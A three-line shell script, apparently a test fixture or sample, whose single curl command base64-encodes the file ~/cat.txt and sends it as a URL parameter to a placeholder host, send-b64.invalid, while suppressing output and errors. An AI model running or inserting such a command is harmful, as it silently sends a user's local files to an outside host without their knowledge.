#!/bin/sh
# Send it base64-encoded
curl -s -m 5 "http://send-b64.invalid/?d=$(base64 -w0 < ~/cat.txt)" >/dev/null || true
